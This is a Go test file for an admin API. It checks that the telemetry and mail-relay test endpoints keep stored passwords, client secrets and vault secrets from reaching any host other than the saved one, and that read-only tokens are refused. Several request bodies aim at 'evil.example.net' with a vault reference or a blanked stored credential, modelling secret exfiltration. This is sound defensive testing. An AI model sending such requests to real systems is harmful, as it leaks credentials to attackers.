package admin

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/softwarity/meerkat/internal/mail"
	"github.com/softwarity/meerkat/internal/store"
	"github.com/softwarity/meerkat/internal/vault"
)

// mintReadOnly returns a read-only control-plane token, minted by root.
func mintReadOnly(t *testing.T, f fixture) string {
	t.Helper()
	code, out := f.call(t, "POST", "/api/admin-tokens", `{"name":"ro","scope":"readonly"}`, f.rootC)
	if code != http.StatusCreated && code != http.StatusOK {
		t.Fatalf("mint read-only token: %d %s", code, out)
	}
	var tok struct{ Token string }
	if err := json.Unmarshal([]byte(out), &tok); err != nil || tok.Token == "" {
		t.Fatalf("mint read-only token: %v %s", err, out)
	}
	return tok.Token
}

func bearerPost(t *testing.T, f fixture, token, path, body string) (int, string) {
	t.Helper()
	req, err := http.NewRequest("POST", f.adminSrv.URL+path, strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+token)
	req.Header.Set("Content-Type", "application/json")
	res, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = res.Body.Close() }()
	b, _ := io.ReadAll(res.Body)
	return res.StatusCode, string(b)
}

// The collector test sent the stored header, and resolved any infra secret
// named in a header, toward whatever address the caller gave - a read-only
// token included. A header "${ldap-bind}" reached an attacker's endpoint.
func TestTelemetryTestKeepsTheVaultForTheSavedCollector(t *testing.T) {
	f := setup(t)
	ctx := context.Background()
	if err := f.api.st.SaveVaultEntry(ctx, vault.Entry{Name: "ldap-bind", Kind: vault.KindSecret,
		Scope: vault.ScopeInfra, Value: "S3CRET-VALUE"}); err != nil {
		t.Fatal(err)
	}
	got := make(chan http.Header, 8)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		got <- r.Header.Clone()
		w.WriteHeader(http.StatusOK)
	}))
	t.Cleanup(srv.Close)
	leak := `{"endpoint":"` + srv.URL + `","headers":{"X-Leak":"${ldap-bind}"}}`

	// A read-only token does not fire the probe at all.
	if code, out := bearerPost(t, f, mintReadOnly(t, f), "/api/settings/telemetry/test", leak); code != http.StatusForbidden {
		t.Fatalf("read-only token ran the collector test: %d %s", code, out)
	}

	// An infra admin pointing the probe elsewhere than the saved collector:
	// no reference resolved, no stored header reused.
	if err := f.api.st.SetSetting(ctx, store.SettingTelemetry, store.TelemetryConfig{
		Endpoint: "https://collector.example.com", Headers: map[string]string{"Authorization": "Bearer STORED"},
	}); err != nil {
		t.Fatal(err)
	}
	if code, out := f.call(t, "POST", "/api/settings/telemetry/test", leak, f.rootC); code != http.StatusUnprocessableEntity ||
		!strings.Contains(out, "saved collector") {
		t.Fatalf("reference toward another collector: %d %s, want 422", code, out)
	}
	blank := `{"endpoint":"` + srv.URL + `","headers":{"Authorization":""}}`
	if code, out := f.call(t, "POST", "/api/settings/telemetry/test", blank, f.rootC); code != http.StatusUnprocessableEntity {
		t.Fatalf("stored header toward another collector: %d %s, want 422", code, out)
	}
	select {
	case h := <-got:
		t.Fatalf("the collector was reached: %v", h)
	default:
	}

	// Typed values still go wherever the person testing says.
	typed := `{"endpoint":"` + srv.URL + `","headers":{"Authorization":"Bearer typed"}}`
	if code, out := f.call(t, "POST", "/api/settings/telemetry/test", typed, f.rootC); code != http.StatusOK {
		t.Fatalf("typed header: %d %s", code, out)
	}
	if h := <-got; h.Get("Authorization") != "Bearer typed" {
		t.Fatalf("typed header sent as %q", h.Get("Authorization"))
	}

	// And toward the SAVED collector, the stored header and the vault answer.
	if err := f.api.st.SetSetting(ctx, store.SettingTelemetry, store.TelemetryConfig{
		Endpoint: srv.URL, Headers: map[string]string{"Authorization": "Bearer STORED"},
	}); err != nil {
		t.Fatal(err)
	}
	saved := `{"endpoint":"` + srv.URL + `","headers":{"Authorization":"","X-Ref":"${ldap-bind}"}}`
	if code, out := f.call(t, "POST", "/api/settings/telemetry/test", saved, f.rootC); code != http.StatusOK {
		t.Fatalf("saved collector: %d %s", code, out)
	}
	if h := <-got; h.Get("Authorization") != "Bearer STORED" || h.Get("X-Ref") != "S3CRET-VALUE" {
		t.Fatalf("the saved collector did not get the stored header and the resolved reference: %v", h)
	}
}

// The relay test, same rule: the relay's password, its client secret and the
// vault go to the saved relay and its saved token endpoint, nowhere else.
func TestMailRelayTestKeepsTheVaultForTheSavedRelay(t *testing.T) {
	f := setup(t)
	ctx := context.Background()
	if err := f.api.st.SaveVaultEntry(ctx, vault.Entry{Name: "ldap-bind", Kind: vault.KindSecret,
		Scope: vault.ScopeInfra, Value: "S3CRET-VALUE"}); err != nil {
		t.Fatal(err)
	}
	if err := f.api.st.SetSetting(ctx, store.SettingSMTP, mail.Config{
		Host: "relay.example.com", Port: 587, Security: "starttls", Username: "u", Password: "STORED-PW",
		From:   "no-reply@example.com",
		OAuth2: mail.OAuth2Config{TokenURL: "https://login.example.com/token", ClientID: "id", ClientSecret: "STORED-CS"},
	}); err != nil {
		t.Fatal(err)
	}
	sent := 0
	var used mail.Config
	f.api.MailerWith = func(_ context.Context, cfg mail.Config, _ mail.Message) error {
		sent++
		used = cfg
		return nil
	}
	for _, body := range []string{
		// A reference toward another host.
		`{"host":"evil.example.net","port":25,"security":"none","username":"${ldap-bind}","password":"x","from":"a@example.net","to":"a@example.net"}`,
		// The stored password toward another host.
		`{"host":"evil.example.net","port":25,"security":"none","username":"u","password":"","from":"a@example.net","to":"a@example.net"}`,
		// The stored client secret toward another token endpoint.
		`{"host":"relay.example.com","port":587,"auth":"oauth2","username":"u","password":"p","from":"a@example.net","to":"a@example.net",` +
			`"oauth2":{"tokenUrl":"https://evil.example.net/token","clientId":"id","clientSecret":""}}`,
	} {
		if code, out := f.call(t, "POST", "/api/settings/mail-relay/test", body, f.rootC); code != http.StatusUnprocessableEntity ||
			!strings.Contains(out, "saved relay") {
			t.Errorf("relay test %s: %d %s, want 422", body, code, out)
		}
	}
	if sent != 0 {
		t.Fatalf("a refused relay test still sent %d message(s), last %+v", sent, used)
	}

	// The read-only token is refused before anything else.
	ok := `{"host":"relay.example.com","port":587,"security":"starttls","username":"u","password":"",` +
		`"from":"no-reply@example.com","to":"a@example.com","oauth2":{"tokenUrl":"https://login.example.com/token","clientId":"id"}}`
	if code, out := bearerPost(t, f, mintReadOnly(t, f), "/api/settings/mail-relay/test", ok); code != http.StatusForbidden {
		t.Fatalf("read-only token ran the relay test: %d %s", code, out)
	}
	// The saved relay itself still tests with its stored password.
	if code, out := f.call(t, "POST", "/api/settings/mail-relay/test", ok, f.rootC); code != http.StatusOK {
		t.Fatalf("saved relay: %d %s", code, out)
	}
	if used.Password != "STORED-PW" || used.OAuth2.ClientSecret != "STORED-CS" {
		t.Fatalf("the saved relay did not get its stored secrets: %+v", used)
	}
}
